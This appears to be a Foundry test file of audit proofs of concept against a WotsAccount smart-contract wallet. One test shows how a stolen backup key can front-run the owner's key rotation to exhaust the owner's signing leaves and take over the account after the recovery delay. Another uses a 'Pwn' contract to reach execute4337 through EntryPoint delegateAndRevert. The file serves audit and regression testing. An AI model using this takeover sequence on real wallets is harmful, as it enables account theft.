// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import "../../src/WotsAccount.sol";

interface VmQ {
    function etch(address, bytes calldata) external;
    function store(address, bytes32, bytes32) external;
    function deal(address, uint256) external;
    function readFileBinary(string calldata) external view returns (bytes memory);
    function warp(uint256) external;
}
interface IEPd { function delegateAndRevert(address target, bytes calldata data) external; }

contract Pwn {
    function go(address acct, address to) external {
        WotsAccount(payable(acct)).execute4337(to, 1 ether, 50_000, "");
    }
}

contract AuditPoC2 {
    VmQ constant vm = VmQ(address(uint160(uint256(keccak256("hevm cheat code")))));
    address payable constant ACCT = payable(address(0xa9));
    address constant EP = 0x0000000071727De22E5E9d8BAf0edAc6f37da032;
    event log_named_uint(string key, uint256 val);
    event log_named_bytes(string key, bytes val);

    /// A stolen BACKUP key front-runs the honest primary's rotate(R) with initiateRecovery(newBackupRoot = R).
    /// rotate then reverts BadRoot inside execute: the primary's leaf (here its LAST leaf) is spent, the
    /// account is exhausted, and the primary can no longer veto -> attacker takes over after recoveryDelay.
    function test_poc_backup_frontruns_rotate_and_exhausts_primary() public {
        (bytes32[6] memory k, bytes memory rotateExec, bytes memory init) =
            abi.decode(vm.readFileBinary("test/fixtures/poc2.bin"), (bytes32[6], bytes, bytes));
        vm.etch(ACCT, address(new WotsAccount(k[0], k[1], 3, k[2], k[3], 3, 7 days, EP)).code);
        vm.store(ACCT, bytes32(uint256(0)), k[0]);
        vm.store(ACCT, bytes32(uint256(1)), k[1]);
        vm.store(ACCT, bytes32(uint256(2)), bytes32(uint256(7)));   // primary down to its last leaf (reserve)
        vm.store(ACCT, bytes32(uint256(4)), k[2]);
        vm.store(ACCT, bytes32(uint256(5)), k[3]);
        vm.warp(1_000_000);
        (bool ok,) = ACCT.call(init);                                  // attacker front-run
        require(ok && WotsAccount(ACCT).pendingBackupRoot() == k[5], "init");
        (ok,) = ACCT.call(rotateExec);                                 // honest rotate lands but inner call fails
        require(ok, "execute itself succeeds");
        emit log_named_uint("nonce after (2^H = 8 => exhausted)", WotsAccount(ACCT).nonce());
        require(WotsAccount(ACCT).root() != k[0] && WotsAccount(ACCT).epoch() == 1, "M-2 regression: rotate must succeed");
        vm.warp(1_000_000 + 7 days);
        WotsAccount(ACCT).finalizeRecovery();
        require(WotsAccount(ACCT).root() == k[4], "attacker tree is now primary after 1x delay");
    }

    /// EntryPoint v0.7 delegateAndRevert lets anyone make the account run an arbitrary execute4337 (msg.sender ==
    /// EntryPoint); effects are always reverted, so this is only a simulation oracle.
    function test_info_delegateAndRevert_reaches_execute4337() public {
        vm.etch(EP, vm.readFileBinary("test/fixtures/entrypoint-v07.bin"));
        vm.etch(ACCT, address(new WotsAccount(keccak256("r"), keccak256("s"), 3, keccak256("b"), keccak256("bs"),
                                               3, 7 days, EP)).code);
        vm.deal(ACCT, 5 ether);
        Pwn p = new Pwn();
        try IEPd(EP).delegateAndRevert(address(p), abi.encodeCall(Pwn.go, (ACCT, address(0xbeef)))) {}
        catch (bytes memory e) { emit log_named_bytes("DelegateAndRevert(success, ret)", e); }
        require(ACCT.balance == 5 ether && address(0xbeef).balance == 0, "reverted");
    }
}
